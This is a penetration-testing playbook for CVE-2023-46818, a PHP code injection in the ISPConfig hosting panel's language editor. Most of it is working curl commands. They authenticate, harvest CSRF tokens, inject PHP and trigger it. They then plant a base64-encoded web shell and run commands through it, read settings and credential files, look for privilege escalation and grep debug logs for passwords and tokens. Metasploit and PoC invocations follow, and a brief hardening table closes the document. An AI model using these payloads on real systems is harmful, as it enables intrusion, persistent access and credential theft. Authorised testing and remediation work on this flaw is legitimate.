# ISPConfig — Pentest Field Playbook

## Target profile

| Property | Value |
|---|---|
| Product | ISPConfig hosting control panel (PHP/MySQL) |
| Vulnerable | ≤ 3.2.11 (fix 3.2.11p1); 3.3.0 / 3.3.0p1 (fix 3.3.0p2) |
| Class | Authenticated admin → PHP code injection → RCE as web/PHP user |
| Entry point | `/admin/language_edit.php` (language editor) |
| Gate | `admin_allow_langedit=yes` in `/usr/local/ispconfig/security/security_settings.ini` |
| Auth | Built-in `admin` superadmin only (other roles unaffected) |

Common deployment facts: web root `/var/www/ispconfig`; admin UI on the HTTP(S) vhost; may be bound to `127.0.0.1` only.

## Enumerate the admin surface

**When to use:** first step of any ISPConfig engagement, before attempting exploitation, to decide whether the panel exists and where it lives.

1. Resolve and probe the vhost:

```bash
curl -skI https://target/ | head -20
curl -sk https://target/admin/login.php | grep -io 'ispconfig[^"<]*' | head
```

2. Enumerate panel-specific paths (200 = present):

```bash
for p in admin/login.php admin/index.php admin/language_edit.php admin/about.php admin/settings/index.php; do
  printf '%s -> ' "$p"; curl -sk -o /dev/null -w '%{http_code}\n' "https://target/$p"
done
```

3. If the panel is bound to localhost only, forward it over SSH and browse `http://127.0.0.1:9001`:

```bash
ssh -L 9001:127.0.0.1:8080 user@target
```

4. Identify version once authenticated (any authenticated page, or via code execution later):

```bash
grep -rn "ispconfig_version\|ISPConfig_VERSION" /usr/local/ispconfig/interface/ 2>/dev/null | head
```

5. Confirm the language-editor precondition. Pre-auth you can only infer it: if `language_edit.php` returns the editor form, the feature is likely enabled. Definitive check requires file read:

```bash
grep -i '^admin_allow_langedit' /usr/local/ispconfig/security/security_settings.ini
```

## Language editor PHP injection (CVE-2023-46818)

**When to use:** authenticated as the built-in `admin` superadmin on ≤ 3.2.11 / 3.3.0 / 3.3.0p1, and `admin_allow_langedit=yes` confirmed or unconfirmed. Goal: RCE in the PHP/web-server context.

### Step 1 — authenticate and keep the session cookie

```bash
BASE=https://target
curl -s -c cj.txt -o login.html "$BASE/admin/login.php"
grep -oP 'name="(s_token|csrf_token|csrf_key)"[^>]*value="\K[^"]+' login.html
```

```bash
curl -s -b cj.txt -c cj.txt -o /dev/null -w '%{http_code}\n' \
  -d "username=admin" -d "password=$PW" -d "s_token=$TOKEN" \
  "$BASE/admin/login.php"
```

Field names vary by release (`s_token` on 3.2.x, `csrf_token` on 3.3.x); inspect `login.html` and use what the form actually contains. Verify the session by fetching an authenticated page and looking for the admin menu.

### Step 2 — harvest CSRF fields from the language editor

```bash
R=$(curl -s -b cj.txt -c cj.txt "$BASE/admin/language_edit.php?lang=en&module=admin&file=messages")
CSRF_ID=$(printf '%s' "$R" | grep -oP 'name="csrf_id"[^>]*value="\K[^"]+')
CSRF_KEY=$(printf '%s' "$R" | grep -oP 'name="csrf_key"[^>]*value="\K[^"]+')
echo "id=$CSRF_ID key=$CSRF_KEY"
```

If the form renders `csrf_id`/`csrf_key` inside hidden inputs, also grab the per-record token if present (`name="csrf_token"`), and send it along.

### Step 3 — inject a record and save

`records[]` is an array field; the value is written verbatim into the language file and later executed by the application.

```bash
PAYLOAD='<?php echo "PWNED-".php_uname(); ?>'
curl -s -b cj.txt -c cj.txt -X POST "$BASE/admin/language_edit.php" \
  --data-urlencode "lang=en" \
  --data-urlencode "module=admin" \
  --data-urlencode "file=messages" \
  --data-urlencode "csrf_id=$CSRF_ID" \
  --data-urlencode "csrf_key=$CSRF_KEY" \
  --data-urlencode "records[]=$PAYLOAD" \
  -o save.html -w '%{http_code}\n'
```

Always `--data-urlencode` the payload; raw `-d` corrupts quotes and `?`/`&`.

### Step 4 — trigger execution

The injected record is evaluated when the language file is loaded. Any page that renders that language triggers it:

```bash
curl -s -b cj.txt "$BASE/admin/index.php" | grep -i 'PWNED-'
```

If the marker does not appear, request the editor itself again, a different language/module pair, or the language JSON directly:

```bash
for u in admin/index.php admin/login.php admin/language_edit.php?lang=en\&module=admin\&file=messages; do
  curl -s -b cj.txt "$BASE/$u" | grep -i 'PWNED-' && echo "hit: $u"
done
```

### Step 5 — out-of-band proof

**When to use:** the target is firewalled with no inbound callback path and you need a blind confirmation of execution.

```bash
PAYLOAD='<?php system("ping -c 1 10.10.10.99"); ?>'
curl -s -b cj.txt -c cj.txt -X POST "$BASE/admin/language_edit.php" \
  --data-urlencode "lang=en" --data-urlencode "module=admin" --data-urlencode "file=messages" \
  --data-urlencode "csrf_id=$CSRF_ID" --data-urlencode "csrf_key=$CSRF_KEY" \
  --data-urlencode "records[]=$PAYLOAD" -o /dev/null
```

Watch ICMP/HTTP callbacks at `10.10.10.99`.

### Step 6 — drop a webshell (preferred persistence-free artifact)

**When to use:** you need a repeatable command channel without re-injecting on every request.

1. Locate a web-reachable directory. Common: `/var/www/ispconfig/admin/`. Confirm the real web root from the vhost config:

```bash
grep -rn "DocumentRoot\|root \|alias " /etc/apache2/sites-enabled/ /etc/nginx/sites-enabled/ 2>/dev/null | head
```

2. Build the base64 body (avoids quoting/bad characters in the POST):

```bash
echo -n '<?php if(isset($_GET["cmd"])){system($_GET["cmd"]);} ?>' | base64 -w0
```

3. Inject a writer payload with that base64 embedded:

```bash
B64=$(echo -n '<?php if(isset($_GET["cmd"])){system($_GET["cmd"]);} ?>' | base64 -w0)
PAYLOAD="<?php file_put_contents('/var/www/ispconfig/admin/shell.php', base64_decode('$B64')); ?>"
curl -s -b cj.txt -c cj.txt -X POST "$BASE/admin/language_edit.php" \
  --data-urlencode "lang=en" --data-urlencode "module=admin" --data-urlencode "file=messages" \
  --data-urlencode "csrf_id=$CSRF_ID" --data-urlencode "csrf_key=$CSRF_KEY" \
  --data-urlencode "records[]=$PAYLOAD" -o /dev/null
```

4. Trigger the write (request any page that loads the language), then use the shell:

```bash
curl -s 'http://127.0.0.1:9001/admin/shell.php?cmd=id'
curl -s 'http://127.0.0.1:9001/admin/shell.php?cmd=whoami'
curl -s --get --data-urlencode 'cmd=cat /usr/local/ispconfig/security/security_settings.ini' \
  'http://127.0.0.1:9001/admin/shell.php'
```

Note the URL-encode the `cmd` value; `&` inside a command will truncate the request.

### Step 7 — assess privilege and escalate context

**When to use:** after you have code execution, to determine whether you already have root or need a local privesc.

```bash
id; whoami; hostname; pwd
sudo -n -l 2>/dev/null
cat /etc/passwd | cut -d: -f1,3,7 | sort -t: -k2 -n | tail -20
ps aux | grep -i 'php\|nginx\|apache' | grep -v grep
```

| Result | Meaning |
|---|---|
| `uid=0(root)` | Panel/PHP served by a root-run process (e.g. `php -S` started by root) → already root |
| `www-data`/`apache`/`nginx` | Web context; look for writable configs, PHP-FPM socket ownership, sudo rules, writable `php.ini`/`security_settings.ini` |
| PHP-FPM pool user with root-owned script | Path to privilege escalation via included config |

Local privesc checks worth running first:

```bash
ls -l /usr/local/ispconfig/interface/config/ /usr/local/ispconfig/security/
find / -writable -type f -perm -4000 2>/dev/null | head -30
find / -name '*.php' -writable 2>/dev/null | grep -E 'web|admin|ispconfig' | head
```

### Step 8 — 3.3.0 / 3.3.0p1 regression handling

**When to use:** version is 3.3.0 or 3.3.0p1 and the Step 3 save silently fails or the payload is stripped.

The language-editor flaw returned in 3.3.0/3.3.0p1; 3.3.0p2 added extra validation before language editing. Preconditions are unchanged.

1. Confirm the version string:

```bash
grep -rn "ispconfig_version\|3\.3\.0" /usr/local/ispconfig/interface/ 2>/dev/null | head
```

2. If the save is rejected, vary the write surface (all still within the same editor):

| Attempt | Change |
|---|---|
| A | Different `lang` (`en`, `de`, `nl`) |
| B | Different `module`/`file` pair (`admin`/`messages`, `admin`/`webmail`, `client`/`messages`) |
| C | Payload split across two records |
| D | Payload with a UTF-8-safe wrapper and no leading whitespace |

3. Validate that the record was actually stored before declaring failure:

```bash
curl -s -b cj.txt "$BASE/admin/language_edit.php?lang=en&module=admin&file=messages" | grep -c 'PWNED-'
```

### Step 9 — credential exposure via rotated debug logs

**When to use:** version 3.3.0/3.3.0p1 with debug logging enabled, and you need credentials or session data rather than code execution.

```bash
find /usr/local/ispconfig/interface/log -type f -perm -004 -name '*.gz' -exec zcat {} + | head
```

Search for secrets in the extracted set:

```bash
find /usr/local/ispconfig/interface/log -type f -perm -004 -name '*.gz' -exec zcat {} + \
  | grep -iE 'password|passwd|secret|api[_-]?key|token|root@' | head -40
```

## Automated exploitation

**When to use:** manual flow is being blocked by CSRF/field churn, or you need repeatable delivery across many hosts.

### Metasploit module (released July 2025)

```bash
use exploit/linux/http/ispconfig_lang_edit_php_code_injection
set RHOSTS 10.10.10.50
set RPORT 8080
set USERNAME admin
set PASSWORD
set TARGETURI /
run
```

Module behaviour: checks `admin_allow_langedit`; if disabled, attempts to enable it — that path requires admin credentials with system-configuration rights. Delivery is a base64-encoded payload through `records[]`, yielding PHP Meterpreter or a custom payload.

### Ready-made Python PoC

```bash
python3 cve-2023-46818.py http://127.0.0.1:9001 admin
```

The script handles CSRF retrieval and payload delivery; supply the password when prompted.

## Detection and reporting evidence

**When to use:** documenting the finding for the client.

| Evidence | Collection |
|---|---|
| Version | `grep -rn "ispconfig_version" /usr/local/ispconfig/interface/` |
| Gate enabled | `grep -i '^admin_allow_langedit' /usr/local/ispconfig/security/security_settings.ini` |
| Injection | `curl -s -b cj.txt "$BASE/admin/index.php" \| grep 'PWNED-'` |
| Code execution | `curl -s 'http://127.0.0.1:9001/admin/shell.php?cmd=id'` |
| Privilege level | `id`, `whoami`, `sudo -n -l` |
| Log exposure | `find /usr/local/ispconfig/interface/log -type f -perm -004 -name '*.gz' \| wc -l` |

## Hardening guidance for the report

| Fix | Action |
|---|---|
| Upgrade | 3.2.11p1 or later (original issue); 3.3.0p2 or later (2025 regression) |
| Disable feature | `admin_allow_langedit=no` in `/usr/local/ispconfig/security/security_settings.ini` |
| Privilege separation | Never run the panel/PHP as root; use PHP-FPM pools that drop to a dedicated user |
| Authentication | Enforce strong credentials on the built-in `admin` account, restrict admin UI by network ACL/VPN |
| Logs | Ensure debug logging is off and rotated logs are not world-readable (`chmod 640`, owned by `root:adm`) |
| Verification | Re-run `grep -i '^admin_allow_langedit'` and confirm the version after remediation |
